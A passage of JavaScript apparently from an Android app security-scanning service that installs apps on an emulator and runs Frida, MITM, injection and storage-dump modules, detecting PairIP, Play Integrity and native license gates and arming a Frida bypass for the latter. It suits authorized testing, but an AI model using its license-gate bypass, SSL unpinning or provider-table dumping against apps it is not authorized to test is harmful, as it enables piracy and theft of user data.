    executed: 0,
    modules: modules.map((module) => ({
      id: module.id,
      label: module.label,
      kind: module.kind,
      safety: module.safety,
      status: "queued",
      reason: null,
    })),
    result: null,
    error: null,
  };
  const finishProgress = (status, body) => {
    if (!state.suiteProgress || state.suiteProgress.reviewId !== reviewId) return;
    sealSuitePayload(body, state.suiteEnvelopeKey);
    state.suiteProgress.status = status;
    state.suiteProgress.current = null;
    state.suiteProgress.completed = Array.isArray(body?.modules) ? body.modules.length : 0;
    state.suiteProgress.modules = (Array.isArray(body?.modules) ? body.modules : []).map((module) => ({
      id: module.id,
      label: module.label,
      kind: module.kind,
      safety: module.safety,
      status: module.status,
      reason: module.reason || null,
    }));
    state.suiteProgress.result = body;
    state.suiteProgress.error = body?.error || null;
  };
  try {
    installed = await installPackage(apkFile, filename, payload.package_name || null, { useInstalled: useInstalledApp, installExternal: Boolean(payload.install_external), stripNative: Boolean(prepared.stripNative) });
    if (installed.error) {
      const body = { status: "failed", reason: installed.error, modules: [] };
      finishProgress("failed", body);
      return { status: 200, body };
    }
    if (installed.skipped) {
      const body = { status: "skipped", reason: installed.reason, modules: [] };
      finishProgress("skipped", body);
      return { status: 200, body };
    }
    const packageName = installed.packageName || payload.package_name || null;
    if (!packageName) {
      return { status: 200, body: { status: "failed", reason: "Could not determine the installed package name.", modules: [] } };
    }
    activePackageName = packageName;
    if (payload.clear_app_data && (installed.method !== "preinstalled" || state.playstore)) {
      await adb(["shell", "pm", "clear", packageName], { timeoutMs: 30000 }).catch(() => null);
      log("cleared app data for unauthenticated baseline", packageName);
      installed.install_actions = [...new Set([...(installed.install_actions || []), "Cleared app data before the unauthenticated baseline."])];
    }
    const livePidBeforePrime = payload.clear_app_data ? "" : await currentPackagePid(packageName);
    const stickyProcessAlive = Boolean(livePidBeforePrime)
      && state.fridaSticky
      && state.fridaSticky.package === packageName
      && String(state.fridaSticky.pid) === String(livePidBeforePrime);
    const abiProbe = stickyProcessAlive ? null : await arm64BridgeSmoke(packageName, nativeAbis).catch(() => null);
    if (abiProbe) {
      const body = { status: "skipped", reason: abiProbe.reason, modules: [] };
      finishProgress("skipped", body);
      return { status: 200, body };
    }
    const launcherActivity = String(payload.launcher_activity || "");

    const needsAppUi = modules.some((module) => moduleNeedsAppUi(module));
    // Apps that target an SDK below 23 are parked on the permission-review
    // screen before their own process starts. Complete that screen once per
    // suite call so Frida, UI modules, and component launches all target a
    // running app instead of the permission controller. Keep an already
    // running instrumented process intact between modules: force-stopping it
    // would drop Frida's startup hooks and rerun license/root gates unchecked.
    if (stickyProcessAlive) {
      log("keeping instrumented app process", packageName, "pid", livePidBeforePrime);
    }
    const prime = stickyProcessAlive ? null : await primeApp(packageName, launcherActivity).catch(() => null);
    if (prime?.reviewSeen) {
      log("legacy permission review detected", `${prime.reviewDismissed ? "dismissed" : "not dismissed"}; ${prime.processes.length} app process(es)`);
    }

    // PairIP aborts the app before its own UI exists. Detect the license gate
    // once per run so UI/instrumentation modules do not churn for minutes on a
    // process that never started. Command-only runs do not need the app UI.
    // PairIP aborts the app before its own UI exists. Detect the license gate
    // once per run so UI/instrumentation modules do not churn for minutes on a
    // process that never started. Native license gates are detected the same
    // way; command-only runs do not need the app UI.
    if (needsAppUi && !state.gate && payload.pairip_preflight !== false && !stickyProcessAlive) {
      await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
      // Clear both buffers so a crash from this launch is unambiguous.
      await adb(["logcat", "-b", "crash", "-c"], { timeoutMs: 15000 }).catch(() => null);
      await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
      await sleep(500);
      await launchApp(packageName, launcherActivity).catch(() => null);
      await sleep(4500);
      const pairip = await detectPairipGate();
      if (pairip) {
        state.gate = { ...pairip, reason: PAIRIP_REASON };
        log("PairIP license gate detected", pairip.detail || "");
      } else {
        const nativeGate = await detectNativeStartupGate(packageName, launcherActivity, { launch: false }).catch(() => null);
        if (nativeGate) {
          state.gate = nativeGate;
          state.gateBypassed = false;
          log("native startup gate detected", nativeGate.detail || "");
          const scriptPath = installNativeGateBypass(reviewId, nativeGate, state.gateHints);
          if (scriptPath) {
            state.nativeGateBypassScript = scriptPath;
            log("native startup gate bypass armed", path.basename(scriptPath));
          } else {
            log("native startup gate bypass could not be armed");
          }
        } else {
          const integrityGate = await detectPlayIntegrityGate(packageName).catch(() => null);
          if (integrityGate) {
            state.gate = integrityGate;
            state.gateBypassed = false;
            log("Play Integrity or App Check gate detected", integrityGate.code || "");
          }
        }
      }
    }

    let exerciseResults = null;
    if (payload.exercise && state.exerciseDoneFor !== reviewId) {
      exerciseResults = await runExercisePlan(payload.exercise, { packageName, launcherActivity, credentials });
      state.exerciseDoneFor = reviewId;
      log("app exercise completed", `${exerciseResults.filter((item) => item.status === "succeeded").length}/${exerciseResults.length} step(s)`);
    }

    for (const module of modules) {
      if (state.suiteCancel === reviewId) {
        const body = { status: "cancelled", reason: "Android scan cancelled.", modules: results, duration_ms: Date.now() - started };
        finishProgress("cancelled", body);
        return { status: 200, body };
      }
      if (state.suiteProgress && state.suiteProgress.reviewId === reviewId) {
        const previous = results[results.length - 1];
        if (previous) {
          const previousEntry = state.suiteProgress.modules.find((item) => item.id === previous.id);
          if (previousEntry) previousEntry.status = previous.status;
          state.suiteProgress.completed = results.length;
        }
        state.suiteProgress.current = { id: module.id, label: module.label };
        const currentEntry = state.suiteProgress.modules.find((item) => item.id === module.id);
        if (currentEntry) currentEntry.status = "running";
      }
      if (module.safety === "state_changing" && !payload.allow_state_changing) {
        results.push({
          id: module.id,
          label: module.label,
          kind: module.kind || "commands",
          safety: module.safety,
          status: "skipped",
          reason: "State-changing module blocked; enable state-changing testing explicitly.",
        });
        continue;
      }
      if (module.kind === "skip") {
        results.push({
          id: module.id,
          label: module.label,
          kind: "skip",
          safety: module.safety || "read_only",
          status: "skipped",
          reason: module.reason || "Module is not available.",
        });
        continue;
      }
      if (module.id === "idor") {
        results.push(deriveIdorModule(module, results));
        continue;
      }
      const gateBypassAttempt = Boolean(state.gate && !state.gateBypassed
        && state.gate.type === "native_gate"
        && state.nativeGateBypassScript
        && module.id === "bypass");
      if (state.gate && !state.gateBypassed && gateBlocksModule(state.gate, module) && !gateBypassAttempt) {
        const loginModule = module.kind === "login";
        const gateType = state.gate.type || "pairip";
        const gateLabel = gateType === "native_gate"
          ? "native startup gate"
          : gateType === "play_integrity"
            ? "Google Play Integrity / App Check gate"
            : "PairIP license gate";
        const gateMessage = gateType === "native_gate"
          ? `Blocked by the native startup gate detected earlier in this run${state.gate.library ? ` (${state.gate.library})` : ""}.`
          : gateType === "play_integrity"
            ? "Blocked by the Play Integrity or Firebase App Check gate detected earlier in this run."
            : "Blocked by the PairIP license gate detected earlier in this run.";
        results.push({
          id: module.id,
          label: module.label,
          kind: module.kind || "commands",
          safety: module.safety,
          status: "skipped",
          reason: gateSkipReason(state.gate),
          observations: [loginModule
            ? { type: "login.gate", gate: gateType, message: `${gateLabel} (${state.gate.library || "application license check"})` }
            : { type: "module.blocked", gate: gateType, message: gateMessage }],
        });
        continue;
      }
      const moduleLauncher = String(module.launcher_activity || launcherActivity || "");
      if (module.kind === "inventory") {
        results.push(runInventoryModule(module));
        continue;
      }
      if (module.kind === "login") {
        const loginResult = await runLoginModule(module, packageName, launcherActivity, credentials);
        // Only a failed/blocked login may arm the PairIP gate. A successful
        // login observation includes the startup script name pairipfix.js;
        // matching that filename used to poison every later module with a
        // false PairIP gate even though the app UI and credentials worked.
        const explicitPairipGate = (loginResult.observations || []).some((item) => (
          item?.type === "login.gate" && item?.gate === "pairip"
        ));
        if (loginResult.status !== "confirmed" && (explicitPairipGate || (loginResult.status === "skipped" && /pairip/i.test(String(loginResult.reason || ""))))) {
          state.gate = { type: "pairip", detail: "PairIP license gate detected by the credentialed access module", reason: PAIRIP_REASON };
        }
        results.push(loginResult);
        continue;
      }
      if (module.kind === "monkey") {
        results.push(await runMonkeyModule(module, packageName, moduleLauncher));
        continue;
      }
      if (module.kind === "matrix") {
        results.push(await runControlMatrixModule(module, packageName, moduleLauncher));
        continue;
      }
      if (module.kind === "frida") {
        const fridaResult = await runFridaModule(module, packageName, moduleLauncher);
        results.push(fridaResult);
        if (gateBypassAttempt) {
          const observed = Array.isArray(fridaResult.observations) ? fridaResult.observations : [];
          const hooked = observed.some((item) => /^bypass\.nativeGate(?:Installed)?$/.test(String(item?.type || "")));
          const crashText = await readCrashBuffer().catch(() => "");
          const pid = await currentPackagePid(packageName).catch(() => "");
          const stillBlocked = !pid || /Native gate locked|SecurityException[\s\S]{0,240}(?:libnativegate|nativegate|licen[cs]e)/i.test(crashText);
          if (hooked && !stillBlocked) {
            state.gateBypassed = true;
            log("native startup gate bypassed", `${fridaResult.label || "bypass"} hooked the native license check`);
          } else {
            log("native startup gate bypass failed", hooked
              ? "the hook installed but the app still did not start"
              : "no native license hook was installed");
          }
        }
        continue;
      }
      if (module.kind === "network") {
        results.push(await runNetworkModule(module, packageName, moduleLauncher));
        continue;
      }
      if (module.kind === "objection") {
        results.push(await runObjectionModule(module, packageName, moduleLauncher));
        continue;
      }
      if (module.id === "injection") {
        results.push(await runInjectionModule(module, packageName, moduleLauncher));
        continue;
      }
      const commands = [];
      for (const command of Array.isArray(module.commands) ? module.commands : []) {
        if (state.suiteCancel === reviewId) {
          return { status: 200, body: { status: "cancelled", reason: "Android scan cancelled.", modules: results, duration_ms: Date.now() - started } };
        }
        const executed = await executeSuiteCommand(command);
        if (!executed) continue;
        executed.expect = command.expect || null;
        commands.push(executed);
        if (executed.timed_out) break;
      }
      // If a component/provider probe leaked sqlite_master, follow it to the
      // actual application rows now instead of stopping at the schema.
      commands.push(...await dumpProviderTables(commands));
      const storageDumps = module.id === "storage_deep" ? parseStorageDatabaseDumps(commands) : [];
      results.push({
        id: module.id,
        label: module.label,
        kind: "commands",
        safety: module.safety || "read_only",
        ...evaluateSuiteCommands(commands, module.expect),
        ...(storageDumps.length ? { data_dumps: storageDumps } : {}),
      });
    }

    const wantsSuiteLogcat = modules.some((module) => module.id === "logging")
      || results.some((module) => module.status === "failed");
    let scoped = { lines: [], parsed: [] };
    let logcatCandidates = [];
    let sensitive = [];
    if (wantsSuiteLogcat) {
      const logcat = await adb(["logcat", "-d", "-t", "800"], { timeoutMs: 30000, maxOutput: 60000 });
      const lines = String(logcat.stdout || "").split(/\r?\n/);
      const pids = (await appProcesses(packageName)).map((item) => item.pid);
      scoped = appLogcat(lines, packageName, pids);
      const candidates = findLogcatCandidates(scoped.parsed, packageName);
      sensitive = candidates
        .filter((candidate) => candidate.rawValue)
        .map((candidate) => ({
          source: "android-logcat",
          kind: candidate.kind,
          label: `${candidate.tag} — ${candidate.reason}`,
          value: candidate.rawValue,
          metadata: { line: candidate.line, tag: candidate.tag, reason: candidate.reason },
        }));
      logcatCandidates = candidates.map(({ rawValue, ...candidate }) => candidate);
    }
    const status = results.some((module) => module.status === "confirmed")
      ? "confirmed"
      : results.some((module) => module.status === "failed")
        ? "failed"
        : "completed";
    const body = {
      status,
      modules: results,
      exercise: exerciseResults,
      package_name: packageName,
      install_method: installed.method,
      install_actions: Array.isArray(installed.install_actions) ? installed.install_actions : [],
      environment: {
        device_mode: deviceMode,
        api_level: state.apiLevel,
        rooted: Boolean(state.rooted),
        frida: Boolean(state.fridaReady),
        installer_spoofed: SPOOF_INSTALLER,
        use_installed_app: useInstalledApp,
      },
      device_mode: deviceMode,
      use_installed_app: useInstalledApp,
      device: state.serial,
      api_level: state.apiLevel,
      gate: state.gate ? { ...state.gate, bypassed: Boolean(state.gateBypassed) } : null,
      logcat_excerpt: redactCommandOutput(scoped.lines.slice(-120).join("\n")),
      logcat_candidates: logcatCandidates,
      sensitive,
      duration_ms: Date.now() - started,
    };
    finishProgress(status, body);
    return { status: 200, body };
  } finally {
    if (cleanupInstalled && activePackageName) {
      await adb(["shell", "am", "force-stop", activePackageName], { timeoutMs: 20000 }).catch(() => {});
      await adb(["uninstall", activePackageName], { timeoutMs: 60000 }).catch(() => {});
    } else if (installed.installedByRunner && installed.packageName && !keepInstalled) {
      await adb(["shell", "am", "force-stop", installed.packageName], { timeoutMs: 20000 }).catch(() => {});
      await adb(["uninstall", installed.packageName], { timeoutMs: 60000 });
    }
    if (cleanupThirdParty) {
      // Warm slots outlive a single review. Remove every third-party package
      // except the app under test when it was intentionally pre-installed.
      const keepPackage = useInstalledApp ? activePackageName : "";
      const listed = await adb(["shell", "pm", "list", "packages", "-3"], { timeoutMs: 30000, maxOutput: 20000 }).catch(() => null);
      const packages = String(listed?.stdout || "")
        .split(/\r?\n/)
        .map((line) => line.replace(/^package:/, "").trim())
        .filter((name) => /^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(name))
        .filter((name) => name !== keepPackage);
      for (const packageName of packages) {
        await adb(["uninstall", packageName], { timeoutMs: 60000, maxOutput: 4000 }).catch(() => {});
      }
    }
    await stopMitm().catch(() => {});
    state.suiteActive = false;
    state.suiteEnvelopeKey = null;
    endRun();
  }
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on("data", (chunk) => {
      size += chunk.length;
      if (size > MAX_BODY) {
        reject(new Error("Request body is too large."));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });
    req.on("end", () => {
      try {
        resolve(JSON.parse(Buffer.concat(chunks).toString("utf8") || "{}"));
      } catch {
        reject(new Error("Request body must be valid JSON."));
      }
    });
    req.on("error", reject);
  });
}

async function refreshDisplaySize() {
  const result = await adb(["shell", "wm size"], { timeoutMs: 10000 }).catch(() => null);
  const text = String(result?.stdout || "");
  const match = text.match(/Override size:\s*(\d+)x(\d+)/) || text.match(/Physical size:\s*(\d+)x(\d+)/);
  if (!match) return null;
  state.displayWidth = Number(match[1]);
  state.displayHeight = Number(match[2]);
  return { width: state.displayWidth, height: state.displayHeight };
}

function deviceHealth() {
  return {
    ok: true,
    ready: state.ready,
    booting: Boolean(state.booting),
    active_runs: Number(state.activeRuns) || 0,
    stream_clients: Number(state.streamClients) || 0,
    suite_active: Boolean(state.suiteActive),
    idle: Number(state.activeRuns || 0) === 0 && !state.booting,
    detail: state.detail,
    device: state.serial,
    display_width: state.displayWidth || null,
    display_height: state.displayHeight || null,
    api_level: state.apiLevel,
    configured_api_level: API_LEVEL,
    abi_fallback: state.mode === "emulator" && state.avd === AVD_NAME_32,
    avd: state.avd || AVD_NAME,
    mode: state.mode,
    default_mode: DEFAULT_DEVICE_MODE,
    playstore: state.playstore,
    playstore_available: playstoreAvailable(),
    external: state.external,
    external_configured: externalConfigured(),
    snapshot: state.snapshot,
    snapshot_enabled: SNAPSHOT_ENABLED,
    snapshot_present: state.avd ? emulatorSnapshotExists(state.avd) : false,
    prewarm: state.prewarm,
    rootable: state.mode === "emulator",
    rooted: state.rooted,
    frida_ready: state.fridaReady,
    frida_reason: state.fridaReason,
    proxy: state.proxy || null,
    mitm_running: Boolean(state.mitm),
    mitm: {
      running: Boolean(state.mitm),
      host: MITM_HOST,
      port: MITM_PORT,
      address: `${MITM_HOST}:${MITM_PORT}`,
      capture: MITM_CAPTURE,
      capture_count: mitmCaptureCount(),
    },
    uptime_seconds: Math.round(process.uptime()),
    load: os.loadavg(),
    memory: {
      rss_mb: Math.round(process.memoryUsage().rss / 1048576),
      heap_used_mb: Math.round(process.memoryUsage().heapUsed / 1048576),
      heap_total_mb: Math.round(process.memoryUsage().heapTotal / 1048576),
    },
    gate: state.gate ? { ...state.gate, bypassed: Boolean(state.gateBypassed) } : null,
    playstore_adb_proxy_port: PLAYSTORE_ADB_PROXY_PORT,
    adb_proxy_port: PLAYSTORE_ADB_PROXY_PORT,
    viewer: state.ready ? { scrcpy: `adb connect 127.0.0.1:${PLAYSTORE_ADB_PROXY_PORT} && scrcpy -s 127.0.0.1:${PLAYSTORE_ADB_PROXY_PORT}` } : null,
    device_review_id: state.deviceReviewId || null,
    modes: {
      emulator: true,
      playstore: playstoreAvailable(),
      external: externalConfigured(),
    },
  };
}

// After an API restart an in-flight suite can leave suiteActive behind even
// though no run is executing. Clear it so another review can use the device.
function clearStaleSuite() {
  if (!state.suiteActive || Number(state.activeRuns) > 0) return;
  state.suiteActive = false;
  state.suiteReviewId = null;
  state.gate = null;
  state.gateReviewId = null;
  state.suiteCancel = null;
}

function deviceLeaseError() {
  if (!state.deviceReviewId) {
    return "The device is not claimed by this review. Open the device or start a verification to claim it.";
  }
  return "The device is leased to another review.";
}

function deviceReviewMatches(reviewId) {
  const requested = String(reviewId || "").trim();
  const leased = String(state.deviceReviewId || "").trim();
  // Both sides must be present and equal. An empty lease or an empty request
  // must never match an arbitrary caller.
  if (!requested || !leased) return false;
  return requested === leased;
}

function finiteCoordinate(value, max = 10000) {
  const number = Number(value);
  return Number.isFinite(number) && number >= 0 && number <= max ? Math.round(number) : null;
}

async function waitForAdb(timeoutMs = 15000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
    const result = await run([...base, "get-state"], { timeoutMs: 5000, maxOutput: 1000 }).catch(() => null);
    if (result?.code === 0 && /device/i.test(String(result.stdout || ""))) return true;
    await sleep(1000);
  }
  return false;
}

function connectScrcpy(port, timeoutMs = 20000) {
  return new Promise((resolve, reject) => {
    const deadline = Date.now() + timeoutMs;
    const attempt = () => {
      if (Date.now() > deadline) {
        reject(new Error("Timed out connecting to the scrcpy server."));
        return;
      }
      const socket = net.connect({ host: "127.0.0.1", port });
      const retry = () => {
        socket.destroy();
        setTimeout(attempt, 300);
      };
      socket.once("error", retry);
      socket.once("connect", () => {
        socket.removeListener("error", retry);
        socket.setNoDelay(true);
        resolve(socket);
      });
    };
    attempt();
  });
}

function startScrcpyStream(res) {
  if (state.streamClients >= 1) return false;
  state.streamClients += 1;
  beginRun();

  let closed = false;
  let serverProcess = null;
  let socket = null;
  let port = null;
  let headerSent = false;
  const session = Symbol("scrcpy");
  state.scrcpySession = session;

  const cleanup = () => {
    if (closed) return;
    closed = true;
    log("scrcpy stream closed");
    const current = state.scrcpySession === session;
    if (current) state.scrcpySession = null;
    try { socket?.destroy(); } catch { /* ignore */ }
    try { serverProcess?.kill("SIGKILL"); } catch { /* ignore */ }
    const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
    if (port) {
      void run([...base, "forward", "--remove", `tcp:${port}`], { timeoutMs: 10000 }).catch(() => null);
    }
    if (current) {
      void run([...base, "shell", "pkill", "-f", "com.genymobile.scrcpy.Server"], { timeoutMs: 10000 }).catch(() => null);
    }
    state.streamClients = Math.max(0, state.streamClients - 1);
    endRun();
  };
  res.on("close", cleanup);
  res.on("error", cleanup);

  (async () => {
    try {
      const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
      log("scrcpy push", state.serial);
      await run([...base, "push", "/opt/scrcpy-server.jar", "/data/local/tmp/scrcpy-server.jar"], { timeoutMs: 30000 });
      log("scrcpy pushed");
      await run([...base, "shell", "pkill", "-f", "com.genymobile.scrcpy.Server"], { timeoutMs: 10000 }).catch(() => null);
      const forwarded = await run([...base, "forward", "tcp:0", "localabstract:scrcpy"], { timeoutMs: 15000 });
      port = Number(String(forwarded.stdout || "").trim());
      log("scrcpy port", port, String(forwarded.stderr || "").trim().slice(0, 120));
      if (!port) throw new Error("Could not allocate a scrcpy port.");
      if (closed) return;

      serverProcess = spawn(base[0], [
        ...base.slice(1),
        "shell",
        "CLASSPATH=/data/local/tmp/scrcpy-server.jar",
        "app_process", "/", "com.genymobile.scrcpy.Server", "2.4",
        "log_level=error",
        "audio=false",
        "control=false",
        "cleanup=false",
        "tunnel_forward=true",
        "send_device_meta=false",
        "send_dummy_byte=false",
        "send_codec_meta=true",
        // Match the smaller guest surface. Keeping the encoded long side at
        // 720 avoids re-introducing the old encoding cost.
        "max_size=720",
        "max_fps=24",
        "video_bit_rate=2000000",
      ], { stdio: ["pipe", "pipe", "pipe"], env: process.env });
      // Keep the adb shell stdin open. With "ignore" (/dev/null) adb sees EOF
      // and terminates the remote app_process immediately, closing the video
      // socket before scrcpy can send its codec metadata.
      serverProcess.stdin.on("error", () => { /* adb may close first */ });
      serverProcess.stdout.on("data", (chunk) => {
        const text = String(chunk || "").trim();
        if (text) log("scrcpy out", text.slice(0, 240));
      });
      serverProcess.stderr.on("data", (chunk) => {
        const text = String(chunk || "").trim();
        if (text) log("scrcpy", text.slice(0, 240));
      });
      serverProcess.on("error", (error) => {
        log("scrcpy process error", String(error?.message || error).slice(0, 240));
      });
      serverProcess.on("close", (code, signal) => {
        log("scrcpy server exited", code, signal || "");
      });

      // adb forward accepts the TCP connection before the device-side
      // LocalServerSocket exists. Connecting in that window creates a dead
      // socket that the server accepts and then closes. Give app_process a
      // moment to create the abstract socket before connecting.
      await sleep(3000);
      socket = await connectScrcpy(port);
      log("scrcpy connected", port);
      if (closed) { socket.destroy(); return; }
      const parser = new ScrcpyH264Parser({
        onMetadata: ({ codec, width, height }) => {
          if (closed) return;
          if (codec !== 0x68323634) throw new Error(`Unsupported scrcpy codec 0x${codec.toString(16)}.`);
          log("scrcpy metadata", width, height);
          res.write(streamHeader(width, height));
          headerSent = true;
        },
        onFrame: ({ config, key, pts, data }) => {
          if (closed) return;
          const written = res.write(Buffer.concat([frameHeader({ config, key, pts, size: data.length }), data]));
          if (!written) {
            socket.pause();
            res.once("drain", () => {
              if (!closed) socket.resume();
            });
          }
        },
      });
      socket.on("data", (chunk) => {
        try { parser.push(chunk); } catch (error) {
          log("scrcpy parse error", String(error?.message || error).slice(0, 240));
          try { res.end(); } catch { /* ignore */ }
          cleanup();
        }
      });
      socket.on("error", (error) => {
        log("scrcpy socket error", String(error?.message || error).slice(0, 240));
      });
      socket.on("close", () => {
        if (!closed) {
          try { res.end(); } catch { /* ignore */ }
          cleanup();
        }
      });
    } catch (error) {
      log("scrcpy start error", String(error?.message || error).slice(0, 240));
      if (!closed) {
        if (!headerSent) {
          try { res.end(); } catch { /* ignore */ }
        }
        cleanup();
      }
    }
  })();
  return true;
}

async function waitForInteractiveIdle(maxWaitMs = 12000) {
  // The user is driving the emulator. Pause new suite work briefly so adb
  // input does not queue behind am/uiautomator commands, then resume
  // automatically once the interaction window expires.
  const deadline = Date.now() + maxWaitMs;
  while (Date.now() < state.interactiveUntil && Date.now() < deadline) {
    if (state.suiteCancel === state.suiteReviewId) return;
    await sleep(100);
  }
}

const SCREENSHOT_CACHE_MS = 400;

async function deviceScreenshotBuffer() {
  // Several UI surfaces poll the screen (playground card, device view). Share
  // one capture instead of spawning concurrent screencap processes, which
  // otherwise queue ahead of the user's taps for several seconds.
  if (state.screenshotInFlight) return state.screenshotInFlight;
  const cached = state.lastScreenshot;
  if (cached && Date.now() - cached.at < SCREENSHOT_CACHE_MS) return cached.buffer;
  const pending = (async () => {
    const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
    for (let attempt = 0; attempt < 2; attempt += 1) {
      const result = await run([...base, "exec-out", "screencap", "-p"], { timeoutMs: 30000, encoding: "binary", maxOutput: 12 * 1024 * 1024 });
      const buffer = Buffer.isBuffer(result.stdout) ? result.stdout : Buffer.from(result.stdout, "binary");
      if (result.code === 0 && buffer.length >= 100) {
        state.lastScreenshot = { at: Date.now(), buffer };
        return buffer;
      }
      if (attempt === 0 && /offline|not found|no devices/i.test(`${result.stderr || ""} ${result.stdout || ""}`)) {
        await waitForAdb(10000);
        continue;
      }
      throw new Error(String(result.stderr || "Could not capture the device screen.").slice(0, 300));
    }
    throw new Error("Could not capture the device screen.");
  })();
  state.screenshotInFlight = pending;
  try {
    return await pending;
  } finally {
    if (state.screenshotInFlight === pending) state.screenshotInFlight = null;
  }
}

function parseManifestComponents(xml, packageName) {
  const groups = { activities: [], services: [], receivers: [], providers: [] };
  const tagPattern = /<(activity|activity-alias|service|receiver|provider)\b([\s\S]*?)>/g;
  let match;
  while ((match = tagPattern.exec(String(xml || "")))) {
    const kind = match[1] === "activity-alias" ? "activity" : match[1];
    const attrs = match[2];
    const nameMatch = /android:name="([^"]+)"/.exec(attrs);
    if (!nameMatch) continue;
    let name = nameMatch[1];
    if (name.startsWith(".")) name = `${packageName}${name}`;
    else if (!name.includes(".")) name = `${packageName}.${name}`;
    const exported = /android:exported="true"/.test(attrs);
    const permission = (/android:permission="([^"]+)"/.exec(attrs) || [])[1] || null;
    const authorities = (/android:authorities="([^"]+)"/.exec(attrs) || [])[1] || null;
    const key = kind === "activity" ? "activities" : kind === "service" ? "services" : kind === "receiver" ? "receivers" : "providers";
    groups[key].push({ name, exported, permission, authorities });
  }
  return groups;
}

async function listPackageComponents(packageName) {
  const safe = packageName.replace(/[^A-Za-z0-9._-]/g, "_");
  const apk = `/tmp/helioscan-${safe}.apk`;
  await waitForAdb(10000);
  let apkPath = null;
  for (let attempt = 0; attempt < 2; attempt += 1) {
    const pathResult = await adb(["shell", "pm", "path", packageName], { timeoutMs: 15000 });
    apkPath = String(pathResult.stdout || "")
      .split(/\r?\n/)
      .map((line) => line.trim())
      .find((line) => line.startsWith("package:"))
      ?.slice("package:".length);
    if (apkPath) break;
    if (attempt === 0) await waitForAdb(10000);
  }
  if (!apkPath) {
    const error = new Error("The package is not installed on this device. Install the APK or run the Android scan, then rescan components.");
    error.status = 409;
    throw error;
  }
  let pull = await adb(["pull", apkPath, apk], { timeoutMs: 120000, maxOutput: 4000 });
  if (pull.code !== 0) {
    await waitForAdb(10000);
    pull = await adb(["pull", apkPath, apk], { timeoutMs: 120000, maxOutput: 4000 });
  }
  if (pull.code !== 0) {
    const error = new Error("Could not pull the installed APK from the device. Confirm the device is online and the app is installed.");
    error.status = 409;
    throw error;
  }
  const manifest = await run(["apkanalyzer", "manifest", "print", apk], { timeoutMs: 60000, maxOutput: 5 * 1024 * 1024 });
  if (manifest.code !== 0) {
    const error = new Error("Could not read the installed manifest with apkanalyzer. Reinstall the APK and try again.");
    error.status = 409;
    throw error;
  }
  return parseManifestComponents(manifest.stdout, packageName);
}

async function launchComponent(packageName, kind, name, authorities = null, timeoutMs = 30000) {
  if (kind === "activity") {
    return adb(["shell", "am", "start", "-n", `${packageName}/${name}`], { timeoutMs, maxOutput: 8000 });
  }
  if (kind === "service") {
    // `am start-foreground-service` was added in Android 8.0 (API 26).
    // Older emulators print the am usage text and never start the service.
    const serviceCommand = Number(state.apiLevel || API_LEVEL) >= 26
      ? "start-foreground-service"
      : "startservice";
    return adb(["shell", "am", serviceCommand, "-n", `${packageName}/${name}`], { timeoutMs, maxOutput: 8000 });
  }
  if (kind === "receiver") {
    return adb(["shell", "am", "broadcast", "-n", `${packageName}/${name}`], { timeoutMs, maxOutput: 8000 });
  }
  if (kind === "provider") {
    const authority = String(authorities || "").split(";")[0].trim();
    if (!authority) throw new Error("This provider has no authority.");
    return adb(["shell", "content", "query", "--uri", `content://${authority}/`], { timeoutMs, maxOutput: 8000 });
  }
  throw new Error("Unsupported component kind.");
}

function normalizeManualCommand(command) {
  let text = String(command || "").trim();
  // `adb logcat` without a dump/tail flag never exits. The web terminal waits
  // on the HTTP response, so turn it into a bounded snapshot.
  if (/\badb\s+(?:shell\s+)?logcat\b/i.test(text) && !/\s(?:-d|--dump|-t|--tail)\b/i.test(text)) {
    text = text.replace(/\badb\s+(shell\s+)?logcat\b/i, (match, shell) => `adb ${shell || ""}logcat -d -t 500`);
  }
  return text;
}

function safeFridaScriptName(value, fallback = "payload.js") {
  let name = path.basename(String(value || fallback)).replace(/[^A-Za-z0-9._-]/g, "_").slice(0, 80);
  if (!name || name === "." || name === "..") name = fallback;
  if (!/\.js$/i.test(name)) name += ".js";
  return name;
}

function safeReviewId(value) {
  const clean = String(value || "").replace(/[^A-Za-z0-9._-]/g, "_").slice(0, 80);
  if (!clean || /^\.+$/.test(clean)) return "unknown";
  return clean;
}

function fridaUploadDir(reviewId) {
  return path.join(FRIDA_UPLOAD_DIR, safeReviewId(reviewId));
}

function listFridaScripts(reviewId) {
  const rows = [];
  const collect = (dir, source) => {
    let names = [];
    try { names = fs.readdirSync(dir).filter((name) => /\.js$/i.test(name)).sort(); } catch { names = []; }
    for (const name of names) {
      let size = 0;
      try { size = fs.statSync(path.join(dir, name)).size; } catch { /* ignore a file that vanished */ }
      rows.push({ name, source, path: path.join(dir, name), size });
    }
  };
  collect(FRIDA_DIR, "builtin");
  collect(fridaUploadDir(reviewId), "uploaded");
  return rows;
}

function resolveFridaScript(name, reviewId) {
  const clean = String(name || "").trim();
  if (!clean || clean !== path.basename(clean) || !/\.js$/i.test(clean)) return null;
  const builtin = path.join(FRIDA_DIR, clean);
  if (fs.existsSync(builtin)) return builtin;
  const uploaded = path.join(fridaUploadDir(reviewId), clean);
  if (fs.existsSync(uploaded)) return uploaded;
  return null;
}

function expandFridaScripts(names) {
  const out = [];
  for (const name of names) {
    if (!out.includes(name)) out.push(name);
    // The Java unpinning script expects the native companion. Keep the
    // historical single-script behavior when it is used in a chain.
    if (name === "ssl-unpinning.js"
      && !names.includes("native-ssl-unpinning.js")
      && !out.includes("native-ssl-unpinning.js")) {
      out.push("native-ssl-unpinning.js");
    }
  }
  return out;
}

function shellQuote(value) {
  return `'${String(value).replace(/'/g, `'\\''`)}'`;
}

async function stopFridaSessions(packageName) {
  await run(["pkill", "-f", `frida -U -f ${packageName}`], { timeoutMs: 5000 }).catch(() => null);
  await run(["pkill", "-f", `frida -U -n ${packageName}`], { timeoutMs: 5000 }).catch(() => null);
}

async function runManualCommand(command) {
  const env = {};
  if (state.serial) env.ANDROID_SERIAL = state.serial;
  if (state.mode === "external" && externalRuntime.server) env.ADB_SERVER_SOCKET = `tcp:${externalRuntime.server}`;
